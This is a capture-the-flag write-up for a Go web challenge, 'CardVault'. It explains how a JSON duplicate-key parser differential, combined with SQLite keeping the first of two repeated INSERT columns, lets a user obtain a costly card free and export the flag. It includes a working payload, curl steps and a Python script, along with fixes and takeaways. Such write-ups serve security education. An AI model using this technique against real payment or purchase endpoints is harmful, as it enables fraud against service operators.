# CardVault — Writeup

**Category:** Web
**Flag:** `Securinets{...}` (local test build ships `Securinets{fake_flag_for_local_testing}`)
**TL;DR:** A **JSON parser differential** combined with an **SQLite duplicate-column quirk** lets you add the million-dollar "Ace of Spades" card to your vault as a *full edition* **for free**, then download the real certificate (the flag) via the export endpoint.

---

## 1. The application

CardVault is a small Go HTTP service (stdlib `net/http` + SQLite via `mattn/go-sqlite3`). Relevant routes ([main.go](cardvault/main.go)):

```
POST /register
POST /login
GET  /listings
GET  /me                 (auth)
POST /collection/add     (auth)   <-- vulnerable
GET  /collection         (auth)
GET  /collection/export  (auth)   <-- delivers the flag
```

Accounts are trivial to create (`POST /register` → bearer token). Each new user starts with a **bankroll of 1000** ([database.go:25](cardvault/database.go#L25)).

### The catalog ([catalog.go](cardvault/catalog.go))

Six cards. Five are cheap. One is the prize:

```go
{ID: "flag-of-spades", Name: "Ace of Spades", Price: 1000000, Rarity: "Ultra Rare", ...}
```

Price **1,000,000** — far beyond the 1000 bankroll, so you can never *legitimately* buy it.

### The assets

Each listing has two files on disk:

```
assets/flag-of-spades/full.txt      <-- the Certificate of Authenticity = THE FLAG
assets/flag-of-spades/preview.txt   <-- "PREVIEW ONLY — WATERMARKED COPY."
```

### How you get a card's content

`GET /collection/export` ([collection.go:250](cardvault/collection.go#L250)) zips up the asset for every row in your collection. For each row it picks the file **based on the `is_preview` column**:

```go
filename := "full.txt"
if item.preview {              // is_preview != 0
    filename = "preview.txt"
}
content, _ := os.ReadFile(filepath.Join(a.assetRoot, item.listingID, filename))
```

So the goal is crisp:

> Get a `collection` row with `listing_id = "flag-of-spades"` **and `is_preview = 0`**, **without paying 1,000,000.**

---

## 2. The vulnerable endpoint: `POST /collection/add`

This handler ([collection.go:140](cardvault/collection.go#L140)) is deliberately paranoid, and that paranoia is the bug. It parses the **same request body twice with two different parsers**, and the two parsers disagree about what the body means.

### Parser A — the "payment" view (struct unmarshal)

```go
var request struct {
    ListingID string `json:"listing_id"`
    IsPreview bool   `json:"is_preview"`
}
json.Unmarshal(raw, &request)
...
if !request.IsPreview {        // only charge for FULL editions
    // check bankroll, subtract listing.Price
}
```

Key facts about Go's `encoding/json` when unmarshalling an object into a struct:

- **Duplicate keys are allowed**, and the **last** occurrence wins.

So if `is_preview` appears twice, `request.IsPreview` takes the **last** value. Send `...,"is_preview":false,"is_preview":true` → `request.IsPreview == true` → the code thinks it's a *preview* → **payment is skipped entirely.**

### Parser B — the "storage" view (streaming token decoder)

Before the struct parse, the handler extracts an *ordered* list of every key/value pair using a streaming `json.Decoder` ([collection.go:21](cardvault/collection.go#L21), `extractRawOrderedFields`):

```go
for dec.More() {
    keyToken, _ := dec.Token()
    key := keyToken.(string)
    var value any
    dec.Decode(&value)
    fields.columns = append(fields.columns, key)   // EVERY key, in order
    fields.values  = append(fields.values, value)
}
```

Unlike the struct parser, this one keeps **every** occurrence of `is_preview`. For our body it produces:

```
columns = ["listing_id", "is_preview", "is_preview"]
values  = ["flag-of-spades",   false,       true    ]
```

`buildInsertArgs` ([collection.go:60](cardvault/collection.go#L60)) then selects *every* column equal (ASCII, case-insensitive) to `is_preview`, converting the bool to an int (`false → 0`, `true → 1`), and appends `listing_id` + `username`:

```
columns = ["is_preview", "is_preview", "listing_id", "username"]
values  = [     0,            1,       "flag-of-spades", "<you>"]
```

and builds the INSERT dynamically:

```go
query := fmt.Sprintf("INSERT INTO collection (%s) VALUES (%s)", strings.Join(columns, ","), placeholders)
// INSERT INTO collection (is_preview,is_preview,listing_id,username) VALUES (?,?,?,?)
```

### The SQLite quirk that seals it

`INSERT INTO collection (is_preview, is_preview, ...)` lists the **same column twice**. SQLite does **not** reject this — and when a column is named more than once in an INSERT, **SQLite keeps the FIRST value and ignores the rest.** Verified locally (SQLite 3.49.1):

```
INSERT INTO collection (is_preview,is_preview,listing_id,username) VALUES (0,1,'flag-of-spades','bob')
-> stored row: is_preview = 0
```

So the stored `is_preview` is **0** (the first value, `false`), even though the struct parser read the **last** value (`true`).

### The two parsers disagree — on purpose

| | value used | consequence |
|---|---|---|
| **Go struct unmarshal** (payment) | **last** `is_preview` = `true` | treated as preview → **no charge** |
| **Streaming decoder → SQLite INSERT** (storage) | **first** `is_preview` = `false` → `0` | stored as **full edition** |

Result: a **full-edition** `flag-of-spades` row in your vault, acquired for **free**. Exporting it reads `full.txt` → the flag.

---

## 3. Why the other guard rails don't stop it

The author clearly anticipated tampering and added several checks — all of which this payload passes:

- **`hasUnicodeFoldAlias`** ([collection.go:89](cardvault/collection.go#L89)) rejects Unicode case-fold look‑alikes of `listing_id`/`is_preview` (e.g. the long‑s `ſ` or Kelvin `K` tricks that Go's JSON folding would otherwise accept). Our keys are plain ASCII `is_preview`, so `asciiEqualFold` is true and `unicodeFoldAlias` returns false — **not rejected.**
- **`validListingField`** ([collection.go:100](cardvault/collection.go#L100)) insists there is **exactly one** `listing_id` whose value equals the struct's `ListingID`. We only send one `listing_id`, so `count == 1` — **passes.**
- **catalog lookup** requires `request.ListingID` to be a real id. The struct sees exactly `"flag-of-spades"`, so `catalogByID[...]` succeeds.
- **`asciiEqualFold`** ([collection.go:115](cardvault/collection.go#L115)) rejects any byte ≥ 0x80, so you can't smuggle a non-ASCII column name past `buildInsertArgs`.

The one thing nobody guarded was **duplicating a legitimate ASCII key** and relying on the *parsers themselves* to resolve the duplicate differently. Struct = last, SQLite = first. That gap is the whole challenge.

> ⚠️ **Gotcha with the pasted payload.** A copy of this exploit sometimes shows the listing id as `flag-of‑spades`, where the second dash is a Unicode non‑breaking hyphen (U+2011), not an ASCII `-` (U+002D). If that sneaks in, the struct's `ListingID` becomes `"flag-of‑spades"`, `catalogByID` lookup **misses**, and you get `404 unknown listing`. The working payload uses **plain ASCII hyphens** throughout: `flag-of-spades`. Only the *duplicate `is_preview` key* matters — don't let a smart‑quote/fancy‑dash editor corrupt the id.

---

## 4. Exploit

### The payload

```json
{
  "listing_id": "flag-of-spades",
  "is_preview": false,
  "is_preview": true
}
```

- `listing_id` → `flag-of-spades` (exact ASCII)
- `is_preview` **twice**: `false` then `true`
  - struct sees the **last** (`true`) → payment skipped
  - SQLite stores the **first** (`false` → `0`) → full edition

### Steps

```bash
BASE=http://TARGET:8080

# 1) Register (fresh account, bankroll 1000)
TOKEN=$(curl -s "$BASE/register" \
  -H 'Content-Type: application/json' \
  -d '{"username":"pwner","password":"pwner"}' | sed -E 's/.*"token":"([^"]+)".*/\1/')

# 2) The parser-differential add (note the duplicate is_preview key)
curl -s "$BASE/collection/add" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  --data-binary '{"listing_id":"flag-of-spades","is_preview":false,"is_preview":true}'
# -> {"status":"added","listing_id":"flag-of-spades"}   (and NOT charged)

# 3) Export and read the flag from full.txt
curl -s "$BASE/collection/export" -H "Authorization: Bearer $TOKEN" -o collection.zip
unzip -p collection.zip flag-of-spades.txt
```

The zip entry `flag-of-spades.txt` contains the Certificate of Authenticity holding the flag.

> Optional sanity check: `GET /me` before/after step 2 shows the bankroll **unchanged at 1000** — confirming the million-dollar card was never paid for. `GET /collection` shows the row as a full edition (`is_preview: false`).

### Python one-liner body note

Don't build the body with a `dict` (any JSON library will collapse the duplicate key before it hits the wire). Send the **raw bytes** literally:

```python
import requests
base = "http://TARGET:8080"
tok = requests.post(f"{base}/register", json={"username":"pwner","password":"pwner"}).json()["token"]
h = {"Authorization": f"Bearer {tok}", "Content-Type": "application/json"}
# raw body with a literal duplicate key:
requests.post(f"{base}/collection/add", headers=h,
              data=b'{"listing_id":"flag-of-spades","is_preview":false,"is_preview":true}')
z = requests.get(f"{base}/collection/export", headers=h).content
open("collection.zip","wb").write(z)
```

---

## 5. Root cause & fix

**Root cause:** the request body is interpreted by two parsers with different duplicate-key semantics (Go struct unmarshal = *last* wins; the hand-rolled streaming decoder feeds *all* keys into a dynamically-built INSERT, and SQLite = *first* wins for a repeated column). The "security" value (payment) and the "stored" value (preview flag) are derived from **different occurrences of the same field**, so an attacker can make them disagree.

**Fixes (any one closes it):**

- **Reject duplicate keys.** In `extractRawOrderedFields`, fail if the same (case-folded) column appears more than once. This single check kills the bug.
- **Build the INSERT from one canonical, de-duplicated set of columns** rather than from the raw ordered fields — and never let the same column be listed twice in a statement.
- **Use a single source of truth:** derive both the payment decision *and* the stored `is_preview` from the one parsed struct value, not from two independent parses of the raw bytes.
- Defense in depth: use a fixed, parameterized `INSERT INTO collection (username, listing_id, is_preview) VALUES (?,?,?)` with hardcoded columns instead of assembling column names from attacker-controlled JSON keys.

---

## 6. Key takeaways

- **Parser differentials are a bug class, not a curiosity.** Whenever the same input is parsed twice, assume the two parsers disagree somewhere (duplicate keys, number precision, trailing data, Unicode folding, comments).
- **Security decisions and stored state must come from the *same* parse of the *same* value.** Here, "do we charge?" and "is it a preview?" read different copies of `is_preview`.
- **SQLite tolerates duplicate column names in INSERT and silently keeps the first** — building SQL column lists from untrusted keys is dangerous even with parameterized *values*.
- The author's ASCII/Unicode-fold guards were solid, which is exactly why the intended path is the one guard they didn't add: **"the same plain key, twice."**
